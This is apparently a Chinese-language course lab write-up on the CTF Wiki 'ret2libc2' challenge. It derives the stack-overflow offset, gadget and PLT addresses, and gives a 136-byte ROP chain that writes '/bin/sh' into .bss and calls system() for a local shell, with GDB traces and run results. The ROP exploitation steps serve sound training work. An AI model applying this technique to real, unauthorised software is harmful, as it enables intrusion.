# ret2libc2 阶段 4 分析

本文记录课程实验 2A 阶段 4 中 ret2libc2 的本地分析与复现。题目来自
CTF Wiki 基础 ROP 页面使用的 `ret2libc2`，与课件第 49-56 页一致。

**结论**：程序有 `gets` 栈溢出，但二进制中**没有** `"/bin/sh"` 字符串。
利用 ROP 链先调用 `gets(buf2)` 把第二行输入 `"/bin/sh"` 写入 `.bss`，
再用 `pop ebx; ret` 平衡栈，最后调用 `system(buf2)`。实际验证：连续
5 次得到 `STAGE4_LIBC2_OK_42`。

## 1. 题目获取与校验

| 项目 | 内容 |
| --- | --- |
| 题目 | CTF Wiki 基础 ROP 示例 `ret2libc2` |
| 来源仓库 | <https://github.com/ctf-wiki/ctf-challenges> |
| 来源提交 | `18d67d158d0729fca20597723c763f475f7968cd`（master，2025-05-01） |
| 源文件路径 | `pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc2/ret2libc2` |
| GitHub blob SHA-1 | `d2a4a4eed64f98749986e6e562565cf572bad66a` |
| 下载日期（UTC） | 2026-11-29 |
| 文件大小 | 9968 字节 |
| SHA-256 | `dbad0d8698945060f287b6ffc685c6bb9802a6da04064e22af94771fad08b238` |

本地文件位于 `cases/ret2libc2/target/ret2libc2`。上游未声明再分发许可，
二进制不提交到本仓库，`target/` 已在 `.gitignore` 中忽略。

获取与校验：

```bash
mkdir -p cases/ret2libc2/target
curl -L -o cases/ret2libc2/target/ret2libc2 \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc2/ret2libc2
chmod +x cases/ret2libc2/target/ret2libc2
sha256sum cases/ret2libc2/target/ret2libc2
# dbad0d8698945060f287b6ffc685c6bb9802a6da04064e22af94771fad08b238
```

`git hash-object` 结果为 `d2a4a4eed64f98749986e6e562565cf572bad66a`，
与上游 blob 一致。

## 2. 文件与架构

```text
ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked,
interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24,
BuildID[sha1]=83535a471d9ef90c3d5ff7f077944fb6021787a1,
with debug_info, not stripped
```

- 32 位 i386，动态链接；运行时使用系统 32 位 libc（本环境 glibc 2.35）。
- 只使用主程序 PLT 中的 `gets`/`system` 和 `.bss` 地址，不需要 libc 基址。
- 用 `ELF.search(b"/bin/sh")` 与 `strings` 检查，二进制中不存在
  `"/bin/sh"`；`secure()` 中的 `system("no_shell_QQ")` 只保证
  `system@plt` 存在。

## 3. 保护机制

`checksec`（pwntools 4.15.1）实际输出：

```text
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
Debuginfo:  Yes
```

程序头：

```text
LOAD      0x000000 0x08048000 0x08048000 0x008c4 0x008c4 R E 0x1000
LOAD      0x000f08 0x08049f08 0x08049f08 0x00138 0x001dc RW  0x1000
GNU_STACK 0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
GNU_RELRO 0x000f08 0x08049f08 0x08049f08 0x000f8 0x000f8 R   0x1
```

| 保护 | 实际状态 | 对本题的影响 |
| --- | --- | --- |
| RELRO | Partial | 与本题无关。 |
| Stack Canary | 未启用 | 覆盖返回地址没有保护值检查。 |
| NX | 已启用 | 不执行栈/数据；本题复用 PLT 中的 `gets` 和 `system`。 |
| PIE | 未启用 | PLT、gadget 和 `.bss` 地址固定。 |
| ASLR | 系统开启 | 不影响固定 PLT/`.bss` 地址；本题不需要 libc 基址。 |

## 4. 输入路径与偏移

关键源码（上游 `ret2libc.c`）：

```c
char buf2[100];

void secure(void)
{
    ...
    if(input == secretcode)
        system("no_shell_QQ");
}

int main(void)
{
    ...
    char buf1[100];

    printf("Something surprise here, but I don't think it will work.\n");
    printf("What do you think ?");
    gets(buf1);

    return 0;
}
```

`main`（`0x08048648`）的关键反汇编：

```asm
08048648 <main>:
 ...
 80486b3: 8d 44 24 1c           lea    eax,[esp+0x1c]
 80486b7: 89 04 24              mov    DWORD PTR [esp],eax
 80486ba: e8 a1 fd ff ff        call   8048460 <gets@plt>
 80486bf: b8 00 00 00 00        mov    eax,0x0
 80486c4: c9                    leave
 80486c5: c3                    ret
```

序言与前面各题相同：`and esp,-16`、`add esp,-0x80` 后
`esp = ebp-0x88`，`s = esp+0x1c = ebp-0x6c`。因此：

- `s` 到保存的 `ebp`：`0x6c`；
- 返回地址在 `ebp+4`，覆盖距离 `0x6c + 4 = 0x70`。

GDB 在 `call gets`（`0x080486ba`）处实测：

```text
s(eax) = 0xffffd28c
ebp    = 0xffffd2f8
ebp-s  = 0x6c (108)
return address at 0xffffd2fc
```

## 5. 题目要素与难点

| 要素 | 地址 | 说明 |
| --- | --- | --- |
| `gets@plt` | `0x08048460` | 用来把 `"/bin/sh"` 写入 `buf2` |
| `system@plt` | `0x08048490` | 最终调用 `system(buf2)` |
| `pop ebx ; ret` | `0x0804843d` | 弹掉 `gets` 的参数，平衡栈 |
| `buf2` | `0x0804a080` | `.bss` 中的 100 字节可写数组 |

难点在于：

1. 二进制中没有 `"/bin/sh"`，不能像 ret2libc1 那样直接引用；
2. `gets` 和 `system` 两个函数都需要参数，必须手动安排两次调用的栈帧；
3. `gets(buf2)` 返回后，栈上还留着它的参数 `buf2`；如果直接进入
   `system@plt`，`system` 会把该值当成返回地址、把下一个值当成参数，
   参数位置会错位。因此用 `pop ebx; ret` 消耗掉 `buf2`，再让
   `system` 看到正确的 `[esp+4]`。

## 6. ROP 链与栈布局

payload（136 字节）：

```text
偏移 0x00-0x6f   'A' * 0x70
偏移 0x70        p32(gets@plt)      0x08048460
偏移 0x74        p32(pop ebx; ret)  0x0804843d
偏移 0x78        p32(buf2)          0x0804a080    <- gets 的参数
偏移 0x7c        p32(system@plt)    0x08048490
偏移 0x80        p32(0xdeadbeef)    占位返回地址
偏移 0x84        p32(buf2)          0x0804a080    <- system 的参数
```

执行顺序：

1. `main` 的 `ret` 弹出 `gets@plt`；此时 `[esp] = pop ebx; ret`
   （gets 的返回地址），`[esp+4] = buf2`（gets 的参数）；
2. `gets` 从第二个输入行读取 `"/bin/sh"` 写入 `buf2`，返回；
3. `pop ebx` 弹出 `buf2`，`ret` 弹出 `system@plt`；
4. 进入 `system` 时 `[esp] = 0xdeadbeef`（占位返回地址），
   `[esp+4] = buf2`；`system(buf2)` 即 `system("/bin/sh")`。

课件第 56 页还给出了一种更短的等价布局：

```text
'A' * 0x70 + gets@plt + system@plt + buf2 + buf2
```

`gets` 返回后直接进入 `system`，此时 `system` 的返回地址是 `buf2`、
参数也是 `buf2`。`system` 会在子 shell 退出后返回并跳到 `buf2`；
`buf2` 中是 `"/bin/sh"` 字符串（`.bss` 不可执行），因此程序随后会崩溃，
但在 shell 存活期间已经完成交互。因此这种短链结构也能拿到 shell。
本脚本采用带 `pop ebx` 的版本，栈布局更明确，也便于用 GDB 核对
两次调用的参数。

## 7. GDB 验证

本题有两次 `gets`（main 的一次、ROP 中的一次），但它们发生在同一进程，
并使用同一个 stdin FILE。第二行即使被 main 的 `gets` 预读，也会留在
该 FILE 缓冲区，ROP 中的 `gets` 会继续读取；因此 GDB 验证直接用包含
两行的普通文件 `/tmp/ret2libc2_flow.bin` 即可，不需要 FIFO。

在 `main` 的 `ret`、`gets@plt` 和 `system@plt` 处断下：

```text
before ret: eip=0x80486c5 esp=0xffffd2fc
0xffffd2fc: 0x08048460 0x0804843d 0x0804a080 0x08048490
0xffffd30c: 0xdeadbeef 0x0804a080 ...

at gets@plt: [esp]=0x804843d [esp+4]=0x804a080
at system@plt: [esp]=0xdeadbeef [esp+4]=0x804a080
0x804a080 <buf2>: "/bin/sh"
```

证明：

1. 栈上依次是 `gets@plt`、`pop ebx; ret`、`buf2`、`system@plt`、
   `0xdeadbeef`、`buf2`；
2. ROP 中的 `gets` 参数是 `buf2`；
3. `system` 的参数也是 `buf2`，且此时 `buf2` 中已经是 `"/bin/sh"`。

## 8. 实际结果

```text
[*] payload 长度：136 字节
[*] gets@plt=0x8048460, system@plt=0x8048490, pop ebx=0x804843d, buf2=0x804a080
[+] 验证通过：system(buf2) 执行了 echo STAGE4_LIBC2_OK_42
```

连续运行 5 次，5/5 通过。

## 9. 失败与修正记录

本题的交互时序风险不在前面的两次 `gets`，而在**验证命令**：

- 两次 `gets` 在同一进程、同一 stdin FILE 中。第二行即使被第一次
  `gets` 预读，也留在该 FILE 缓冲区，第二次 `gets` 仍能读到；上游
  参考脚本连续 `sendline` 两行也是这个原因。
- 真正的风险是：ROP 中的 `gets` 返回后，程序调用 `system()`，它
  `fork`/`exec` 子 shell。如果验证命令在这之前就被父进程的 stdio
  缓冲预读，子 shell 读的是文件描述符，不会看到父进程缓冲区中的命令。
- 处理：`solve.py` 在发送 `"/bin/sh"` 之后等待 `--delay`（默认 0.3 秒），
  让 ROP `gets` 消费第二行并进入 `system`，再发送验证命令。GDB 验证
  不发送第三个输入，因此用普通两行文件即可。
- 这属于交互时序问题，不是 ROP 链或地址错误；GDB 断点确认了两次调用
  的参数和 `buf2` 内容。

（最初版本把风险归因于“第二次 gets 会丢第二行”，复核后确认该机制
不成立：同一 FILE 的预读数据会留给下一次读取，已按实际情况修正。）

本阶段未出现其它 exploit 运行失败。

## 10. 限制与结论失效条件

- 地址依赖该二进制且 No PIE；重新编译后 PLT、gadget、`buf2` 地址可能改变。
- `buf2` 必须可写、可读；本题的 `.bss` 满足，且不需要可执行。
- 若第一次 `gets` 后没有合适的 `pop; ret` gadget，需要换用其它平衡栈的
  gadget 或直接进入 `system` 的短链。
- 本题只使用主程序 PLT，不需要 libc 基址；libc 版本影响 `system` 实现，
  但不影响这些固定地址。
- 若启用 canary，覆盖返回地址前会触发检查。
- 获得的是题目进程的本地 shell，权限与启动题目进程的用户相同。

## 11. 干净环境的复现步骤

```bash
git clone https://github.com/zhangxiaopenpen/rop-2a-2026.git
cd rop-2a-2026
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

mkdir -p cases/ret2libc2/target
curl -L -o cases/ret2libc2/target/ret2libc2 \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc2/ret2libc2
chmod +x cases/ret2libc2/target/ret2libc2
sha256sum cases/ret2libc2/target/ret2libc2
# 必须为 dbad0d8698945060f287b6ffc685c6bb9802a6da04064e22af94771fad08b238

python cases/ret2libc2/solve.py --check
```

## 12. 验收对照

| 阶段 4（ret2libc2）验收项 | 对应内容 |
| --- | --- |
| 缺少字符串时的组织方式 | 第 5、6 节 |
| 两次调用的栈帧与平衡 | 第 5、6 节 |
| 偏移推导与实际验证 | 第 4、7 节 |
| 与 ret2libc1 的条件差异 | 第 5 节 |
| 脚本只针对本地授权题目 | 第 6、8 节 |
| 成功、失败、限制 | 第 8-10 节 |

## 13. 提交记录

- 阶段 4（ret2libc2）主体提交：`a0f993b`（与 ret2libc1 同一提交）。
- 后续文档修正提交：见 `git log --oneline -- cases/ret2libc2`。
- 远端分支：`origin/main`。

## 参考资料

- 课程课件《实验 2 讲解 2026.pdf》，第 49-56 页。
- CTF Wiki 基础 ROP：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>
- 题目仓库：<https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc2>
- 题目源码与参考脚本来自上述仓库（`ret2libc.c`、`exploit.py`）；本文的
  偏移推导、GDB 验证、两次 gets 的时序处理与脚本为本次实验实际完成。
